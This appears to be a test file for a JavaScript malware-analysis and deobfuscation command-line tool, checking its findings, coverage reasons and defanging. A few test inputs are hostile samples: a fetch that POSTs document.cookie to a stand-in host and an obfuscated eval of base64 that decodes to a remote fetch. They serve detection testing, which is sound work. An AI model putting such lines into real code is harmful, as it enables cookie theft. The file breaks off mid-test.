import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import { analyzeSync as analyze } from '../src/index.js';

const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));

async function inTempDir(run) {
  const directory = await mkdtemp(join(tmpdir(), 'jsdecoder-cli-'));
  try {
    await run(directory);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
}

function invoke(args, input, timeout = 10_000) {
  return spawnSync(process.execPath, [cli, ...args], {
    input,
    encoding: 'utf8',
    timeout,
    maxBuffer: 16 * 1024 * 1024,
  });
}

test('analyzes a UTF-8 source file and renders the report', async () => {
  await inTempDir(async (directory) => {
    const sourcePath = join(directory, 'sample.js');
    await writeFile(sourcePath, "fetch('https://example.test/data');", 'utf8');
    const result = invoke(['analyze', sourcePath]);
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout, /network-request/);
    assert.equal(result.stderr, '');
  });
});

test('reads source from stdin and emits parseable JSON with --json', () => {
  const result = invoke(['analyze', '-', '--json'], "fetch('https://example.test/data');");
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.sourceBytes, Buffer.byteLength("fetch('https://example.test/data');"));
  assert.ok(report.findings.some((finding) => finding.id === 'network-request'));
});

test('writes analysis diagnostics to stderr while keeping JSON reports intact', () => {
  const source = 'const broken = ;';
  const human = invoke(['analyze', '-'], source);
  assert.equal(human.status, 0, human.stderr);
  assert.match(human.stdout, /Risk:/);
  assert.ok(!human.stdout.includes('parse error'));
  assert.match(human.stderr, /parse error/);

  const json = invoke(['analyze', '-', '--json'], source);
  assert.equal(json.status, 0, json.stderr);
  assert.ok(JSON.parse(json.stdout).metadata.diagnostics.some((item) => item.includes('parse')));
  assert.match(json.stderr, /parse error/);
});

test('rejects unknown command-line flags with usage on stderr', () => {
  const result = invoke(['analyze', '--mystery'], 'const x = 1;');
  assert.equal(result.status, 1);
  assert.equal(result.stdout, '');
  assert.match(result.stderr, /Usage: jsdecoder/);
  assert.ok(!result.stderr.includes('ENOENT'));
});

test('returns exit code 2 and a concise diagnostic when source exceeds the limit', async () => {
  await inTempDir(async (directory) => {
    const sourcePath = join(directory, 'large.js');
    await writeFile(sourcePath, Buffer.alloc(2 * 1024 * 1024 + 1, 0x61));
    const result = invoke(['analyze', sourcePath, '--json']);
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.match(result.stderr, /2 MiB/);
    assert.ok(!result.stderr.includes(' at '));
  });
});

test('treats submitted JavaScript as data and never executes it', () => {
  const source = 'eval((process.stdout.write("JSDECODER_SOURCE_EXECUTED"), "1"));';
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  // The report quotes the source as evidence, so the marker may appear inside the JSON; running the
  // source would print it bare, ahead of the report.
  assert.ok(result.stdout.startsWith('{'), result.stdout.slice(0, 80));
  assert.equal(result.stdout.split('JSDECODER_SOURCE_EXECUTED').length - 1,
    JSON.stringify(JSON.parse(result.stdout)).split('JSDECODER_SOURCE_EXECUTED').length - 1);
  assert.ok(!result.stderr.includes('JSDECODER_SOURCE_EXECUTED'));
  assert.ok(JSON.parse(result.stdout).findings.some((finding) => finding.id === 'dynamic-code-execution'));
});

test('beautify and decode commands consume source and produce text output', async () => {
  const beautified = invoke(['beautify', '-'], 'const x={a:1};');
  assert.equal(beautified.status, 0, beautified.stderr);
  assert.match(beautified.stdout, /const x/);
  const decoded = invoke(['decode', '-'], "const payload = 'SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==';");
  assert.equal(decoded.status, 0, decoded.stderr);
  assert.match(decoded.stdout, /Hello from static data/);
});

test('deobfuscate prints the readable source and every decoded layer', () => {
  const result = invoke(['deobfuscate', '-'], 'var k = "ev" + "al"; window[k](atob("ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC94Jyk="));');
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stdout, /window\.eval\(/);
  assert.match(result.stdout, /layer 1, via eval/);
  assert.match(result.stdout, /fetch\('https:\/\/c\.example\.net\/x'\)/);
});

test('the readable report lists where each finding occurs and how far to trust it', () => {
  const result = invoke(['analyze', '-'], 'eval(a);\neval(b);\nfetch("https://c.example.net/x", { method: "POST", body: document.cookie });');
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stdout, /Confidence: medium/);
  assert.match(result.stdout, /could not be resolved statically/);
  assert.match(result.stdout, /line 1: eval\(a\)/);
  assert.match(result.stdout, /line 2: eval\(b\)/);
  assert.match(result.stdout, /cookies → https:\/\/c\.example\.net\/x/);
  assert.match(result.stdout, /https:\/\/c\.example\.net\/x/);
});

test('--defang makes indicators unclickable in both output formats', () => {
  const source = 'fetch("https://c.example.net/x");';
  assert.match(invoke(['analyze', '-', '--defang'], source).stdout, /hxxps:\/\/c\[\.\]example\[\.\]net\/x/);
  const report = JSON.parse(invoke(['analyze', '-', '--json', '--defang'], source).stdout);
  assert.deepEqual(report.indicators.urls, ['hxxps://c[.]example[.]net/x']);
  assert.deepEqual(report.indicators.domains, ['c[.]example[.]net']);
});

test('coverage distinguishes exact byte limit, refusal, and invalid UTF-8', () => {
  const args = ['analyze', '-', '--json', '--coverage', '--max-bytes', '4'];
  const exact = invoke(args, '/*' + '*/');
  assert.equal(exact.status, 0);
  assert.equal(JSON.parse(exact.stdout).coverage.observedBytes, 4);
  const over = invoke(args, '12345');
  assert.equal(over.status, 2);
  assert.deepEqual(JSON.parse(over.stdout), { coverage: {
    state: 'unread', reasons: ['source_limit'], observedBytes: 5, limitBytes: 4,
  } });
  const bytes = Buffer.from([47, 47, 255]);
  const expanded = invoke(args, bytes);
  assert.equal(expanded.status, 2);
  assert.equal(JSON.parse(expanded.stdout).coverage.decodedBytes, 5);
  const invalid = JSON.parse(invoke(['analyze', '-', '--json'], bytes).stdout);
  assert.equal(invalid.coverage.state, 'partial');
  assert.ok(invalid.coverage.reasons.includes('invalid_utf8'));
  assert.equal(invalid.coverage.observedBytes, 3);
  assert.equal(invoke(['analyze', '-', '--coverage'], '1').status, 1);
});

test('coverage does not use the absence or presence of a finding as a parse result', () => {
  const run = s => JSON.parse(invoke(['analyze', '-', '--json'], s).stdout);
  assert.equal(run('let n = 1;').coverage.state, 'parsed');
  const broken = run('let = (');
  assert.equal(broken.coverage.state, 'partial');
  assert.ok(broken.coverage.reasons.includes('parse_incomplete'));
});

test('CLI reports external script exclusions as partial coverage even with emulation', () => {
  const source = '<script src="https://cdn.example.test/app.js"></script>';
  for (const mode of [[], ['--emulate']]) {
    const result = invoke(['analyze', '-', '--json', ...mode], source);
    assert.equal(result.status, 0, result.stderr);
    const report = JSON.parse(result.stdout);
    assert.equal(report.metadata.parsed, true);
    assert.equal(report.coverage.state, 'partial');
    assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
    assert.ok(!report.coverage.reasons.includes('parse_incomplete'));
    assert.deepEqual(report.input.externalScripts, ['https://cdn.example.test/app.js']);
    if (mode.length) assert.equal(report.emulation.ran, false);
  }

  const human = invoke(['analyze', '-'], source);
  assert.equal(human.status, 0, human.stderr);
  assert.match(human.stdout, /External script contents were not analyzed/);
});

for (const [kind, code] of [
  ['static module dependencies', 'import "./setup.js"; export * from "./helpers.js";'],
  ['resolved dynamic module dependencies', 'import("./setup.js"); import("./" + "helpers.js");'],
  ['resolved worker scripts', 'new Worker("./setup.js"); new SharedWorker("./" + "helpers.js");'],
  ['module-relative worker scripts', 'new Worker(new URL("./setup.js", import.meta.url)); new SharedWorker(new URL("./" + "helpers.js", import.meta.url));'],
]) {
  test(`CLI marks ${kind} as unanalyzed in the verdict and JSON coverage`, () => {
    const source = `<script type="module">${code}</script>`;
    const result = invoke(['analyze', '-', '--json'], source);
    assert.equal(result.status, 0, result.stderr);
    const report = JSON.parse(result.stdout);
    assert.equal(report.metadata.parsed, true);
    assert.equal(report.coverage.state, 'partial');
    assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
    assert.ok(!report.coverage.reasons.includes('parse_incomplete'));
    assert.equal(report.verdict.confidence, 'medium');
    assert.deepEqual(report.input.externalScripts, ['./setup.js', './helpers.js']);
    assert.ok(!report.coverage.reasons.includes('unresolved_dynamic_import'));
    assert.ok(!report.coverage.reasons.includes('unresolved_worker_script'));
    const human = invoke(['analyze', '-'], source);
    assert.equal(human.status, 0, human.stderr);
    assert.match(human.stdout, /External script contents were not analyzed/);
  });
}

test('CLI reports module-relative URL aliases and remaining unresolved imports', () => {
  const source = `const path = new URL('./module.js', import.meta.url);
    import(path);
    importScripts(new URL('../helper.js', import.meta.url), new URL(runtimePath, import.meta.url));`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./module.js', '../helper.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
  assert.ok(report.coverage.reasons.includes('unresolved_import_scripts'));
  assert.ok(!report.coverage.reasons.includes('unresolved_dynamic_import'));
});

test('CLI reports static URL destinations alongside an invalid base', () => {
  const source = `new Worker(new URL('https://example.test/worker.js'));
    const u = new URL('./helper.js', 'https://example.test/assets/');
    importScripts(u.href);
    CSS.paintWorklet.addModule(new URL('./paint.js', 'invalid base'));`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['https://example.test/worker.js', 'https://example.test/assets/helper.js']);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedImportScripts, undefined);
  assert.equal(report.input.unresolvedWorkletModules, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['external_scripts_not_analyzed', 'unresolved_worklet_module', 'limited_confidence']);
});

test('CLI reports script load coverage from destructured aliases', () => {
  const source = `const { Worker: Start } = globalThis;
    new Start('./worker.js');
    const { SharedWorker: Share, importScripts: load } = self;
    new Share('./shared.js');
    load('./shared.js', helperPath);
    const { serviceWorker } = navigator;
    serviceWorker.register('./sw.js');
    serviceWorker.register(workerPath);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.input.externalScripts, ['./worker.js', './shared.js', './sw.js']);
  for (const reason of ['external_scripts_not_analyzed', 'unresolved_worker_script', 'unresolved_import_scripts']) {
    assert.ok(report.coverage.reasons.includes(reason), report.coverage.reasons.join());
  }
});

test('CLI reports known Worklet modules and their own unresolved coverage reason', () => {
  const source = `const audio = new AudioContext().audioWorklet;
    audio.addModule(...['./audio.js']);
    CSS.paintWorklet.addModule(runtimePaint);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.parsed, true);
  assert.deepEqual(report.input.externalScripts, ['./audio.js']);
  assert.equal(report.input.unresolvedWorkletModules, true);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /worklet module destination could not be resolved/i);
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['external_scripts_not_analyzed', 'unresolved_worklet_module', 'limited_confidence']);
});

test('CLI reports known loader spread destinations and remaining unknown script arguments', () => {
  const source = `new Worker(...['./worker.js'], ...runtimeOptions);
    new SharedWorker(...['./shared.js']);
    navigator.serviceWorker.register(...['./service.js']);
    importScripts(...['./helper.js']);
    importScripts(...runtimeScripts, './last.js');`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./worker.js', './shared.js', './service.js', './helper.js', './last.js']);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['external_scripts_not_analyzed', 'unresolved_import_scripts', 'limited_confidence']);
});

test('CLI combines DOM script and Service Worker destinations in coverage', () => {
  const source = `navigator.serviceWorker.register('./setup.js'); navigator.serviceWorker.register(workerPath);
    const script = document.createElement('script'); script.src = './setup.js'; document.head.appendChild(script);
    const other = document.createElement('script'); other.src = scriptPath; document.head.append(other);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.input.externalScripts, ['./setup.js']);
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
  assert.ok(report.coverage.reasons.includes('unresolved_worker_script'));
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports external scripts in a static srcdoc on an inserted iframe', () => {
  const result = invoke(['analyze', '-', '--json'], `const frame = document.createElement('iframe');
    frame.setAttribute('srcdoc', '<script src="./frame.js"></script>');
    document.body.append(frame);`);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./frame.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
});

test('CLI reports a fragment iframe dependency while excluding direct fragment scripts', () => {
  const markup = '<script src="./inert.js"></script>' +
    '<iframe srcdoc="&lt;script src=&quot;./preview.js&quot;&gt;&lt;/script&gt;"></iframe>';
  const source = `document.body.insertAdjacentHTML('beforeend', ${JSON.stringify(markup)});`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./preview.js']);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
});

test('CLI reports an unresolved iframe srcdoc independently of unresolved script destinations', () => {
  const result = invoke(['analyze', '-', '--json'], `const frame = document.createElement('iframe');
    frame.setAttributeNS('', 'srcdoc', runtimeMarkup);
    document.body.append(frame);`);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.parsed, true);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /iframe srcdoc.*could not be resolved/i);
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['unresolved_iframe_srcdoc', 'limited_confidence']);
});

test('CLI reports partial coverage for indeterminate compound iframe srcdoc', () => {
  const source = `const frame = document.createElement('iframe');
    frame.srcdoc = '<p>Preview</p>';
    frame.srcdoc += runtimeMarkup;
    frame.srcdoc ||= '<script src="./skipped.js"></script>';
    document.body.lastElementChild.append(frame);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_iframe_srcdoc'));
});

test('CLI reports external scripts from a single document.writeln call', () => {
  const result = invoke(['analyze', '-', '--json'], `document.writeln('<scr', 'ipt src="./widget.js"></script>');`);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./widget.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
});

test('CLI reports known document writes alongside indeterminate written HTML', () => {
  const source = `document.write(...['<script src="./known.js"></script>']);
    document.writeln(...runtimeMarkup, '<script src="./unsure.js"></script>');`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.metadata.parsed, true);
  assert.deepEqual(report.input.externalScripts, ['./known.js']);
  assert.equal(report.input.unresolvedDocumentWrite, true);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /HTML passed to document\.write\(\) or document\.writeln\(\).*could not be resolved/i);
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['external_scripts_not_analyzed', 'unresolved_document_write', 'limited_confidence']);
});

test('CLI keeps a DOM destination unresolved when a compound type write may enable the script', () => {
  const source = `const script = document.createElement('script');
    script.type = 'application/';
    script.type += 'javascript';
    script.src = runtimePath;
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports an unknown source for a script created in the HTML namespace', () => {
  const source = `const script = document.createElementNS('http://www.w3.org/1999/xhtml', 'script');
    script.src = runtimePath;
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports an unresolved SVG href reached through a DOM collection item', () => {
  const source = `const script = document.createElementNS('http://www.w3.org/2000/svg', 'script');
    script.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', './fallback.js');
    script.setAttribute('href', runtimePath);
    document.querySelectorAll('svg').item(0).append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports unresolved SVG and iframe coverage through DOM property lookups', () => {
  const source = `const script = document.createElementNS('http://www.w3.org/2000/svg', 'script');
    script.setAttribute('href', runtimePath);
    document.querySelector('svg').children.item(0).after(script);
    const frame = document.createElement('iframe');
    frame.srcdoc = runtimeMarkup;
    document.scripts.namedItem('anchor').after(frame);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
  assert.ok(report.coverage.reasons.includes('unresolved_iframe_srcdoc'));
});

test('CLI reports unresolved SVG scripts and srcdoc through relative DOM lookups', () => {
  const source = `const script = document.createElementNS('http://www.w3.org/2000/svg', 'script');
    script.setAttribute('href', runtimePath);
    document.querySelector('svg').previousElementSibling.after(script);
    const frame = document.createElement('iframe');
    frame.srcdoc = runtimeMarkup;
    document.querySelector('main').parentElement.children[0].append(frame);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
  assert.ok(report.coverage.reasons.includes('unresolved_iframe_srcdoc'));
});

test('CLI flags indeterminate text in a recognized inline classic script', () => {
  const source = `const script = document.createElement('script');
    script.text = "import('./old.js')";
    script.textContent = runtimeScript;
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_inline_script'));
});

test('CLI flags indeterminate inline module text alongside recovered dependencies', () => {
  const source = `const known = document.createElement('script');
    known.type = 'module'; known.text = "import './known.js';"; document.head.append(known);
    const unknown = document.createElement('script');
    unknown.type = 'module'; unknown.textContent = runtimeCode; document.body.append(unknown);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./known.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.deepEqual(report.coverage.reasons, ['external_scripts_not_analyzed', 'unresolved_dom_inline_script', 'limited_confidence']);
});

test('CLI reports partial coverage for indeterminate inline text appended before fragment connection', () => {
  const source = `const fragment = document.createDocumentFragment();
    const script = document.createElement('script');
    script.type = 'module';
    script.text = "import './stale.js';";
    fragment.append(script);
    script.append(runtimeText);
    document.head.append(fragment);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_inline_script'));
});

test('CLI reports unresolved inline text and srcdoc after native fragment transfer', () => {
  const source = `const fragment = document.createDocumentFragment();
    const script = document.createElement('script');
    script.text = runtimeCode;
    const frame = document.createElement('iframe');
    frame.srcdoc = runtimeMarkup;
    fragment.append(script, frame);
    document.body.replaceChildren(fragment);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_inline_script'));
  assert.ok(report.coverage.reasons.includes('unresolved_iframe_srcdoc'));
});

test('CLI reports unresolved inline text and srcdoc from positional fragment mutations', () => {
  const source = `const fragment = document.createDocumentFragment();
    const placeholder = document.createElement('div');
    const script = document.createElement('script');
    const frame = document.createElement('iframe');
    fragment.insertBefore(placeholder, null);
    fragment.insertBefore(script, placeholder);
    fragment.replaceChild(frame, placeholder);
    script.textContent = runtimeCode;
    frame.srcdoc = runtimeMarkup;
    document.body.append(fragment);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.input.unresolvedDOMInlineScripts, true);
  assert.equal(report.input.unresolvedIframeSrcdoc, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_inline_script'));
  assert.ok(report.coverage.reasons.includes('unresolved_iframe_srcdoc'));
});

test('CLI reports an unknown DOM script destination inserted via a literal spread', () => {
  const source = `const script = document.createElement('script');
    script.src = runtimePath;
    document.head.append(...[script]);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports an unknown DOM script destination after a scoped lookup', () => {
  const source = `const script = document.createElement('script');
    script.src = runtimePath;
    document.head.querySelectorAll('meta')[0].after(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports an unknown script destination from a DOM sibling insertion', () => {
  const source = `const script = document.createElement('script');
    script.src = runtimePath;
    document.currentScript.after(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI flags unresolved src for a late-created DOM script', () => {
  const source = `let script;
    script = document.createElement('script');
    script.src = runtimePath;
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports a compound DOM src with an unreadable previous URL', () => {
  const source = `const script = document.createElement('script');
    script.src = './previous.js';
    script.src += suffix;
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports an unresolved src set in the null namespace', () => {
  const source = `const script = document.createElement('script');
    script.setAttributeNS(null, 'src', runtimePath);
    document.head.append(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI omits superseded DOM script destinations and their unresolved reason', () => {
  const source = `const script = document.createElement('script');
    script.src = runtimePath;
    script.setAttribute('src', './current.js');
    document.head.appendChild(script);`;
  const result = invoke(['analyze', '-', '--json'], source);
  assert.equal(result.status, 0, result.stderr);
  const report = JSON.parse(result.stdout);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.coverage.state, 'partial');
  assert.ok(report.coverage.reasons.includes('external_scripts_not_analyzed'));
  assert.ok(!report.coverage.reasons.includes('unresolved_dom_script'));
});

test('CLI reports unresolved worker scripts with or without known destinations', () => {
  for (const known of [[], ['./setup.js']]) {
    const source = `${known.length ? `new Worker(${JSON.stringify(known[0])});` : ''} new SharedWorker(workerPath);`;
    const result = invoke(['analyze', '-', '--json'], source);
    assert.equal(result.status, 0, result.stderr);
    const report = JSON.parse(result.stdout);
    assert.equal(report.metadata.parsed, true);
    assert.equal(report.coverage.state, 'partial');
    assert.ok(report.coverage.reasons.includes('unresolved_worker_script'));
    assert.equal(report.coverage.reasons.includes('external_scripts_not_analyzed'), known.length > 0);
    assert.equal(report.verdict.confidence, 'medium');
    assert.deepEqual(report.input.externalScripts, known);
    assert.equal(report.input.unresolvedWorkerScripts, true);
  }
});

test('CLI reports unresolved importScripts destinations with or without known ones', () => {
  for (const [source, known] of [
    [`self.importScripts('./setup.js', path, './' + 'helpers.js');`, ['./setup.js', './helpers.js']],
    [`importScripts(path);`, []],
  ]) {
    const result = invoke(['analyze', '-', '--json'], source);
    assert.equal(result.status, 0, result.stderr);
    const report = JSON.parse(result.stdout);
    assert.equal(report.metadata.parsed, true);
    assert.equal(report.coverage.state, 'partial');
    assert.ok(report.coverage.reasons.includes('unresolved_import_scripts'));
    assert.equal(report.coverage.reasons.includes('external_scripts_not_analyzed'), known.length > 0);
    assert.equal(report.verdict.confidence, 'medium');
    assert.deepEqual(report.input.externalScripts, known);
    assert.equal(report.input.unresolvedImportScripts, true);
    assert.match(report.verdict.reasons.join(), /importScripts\(\) destination could not be resolved/i);
  }
});

test('CLI reports unresolved import destinations alongside known external scripts', () => {
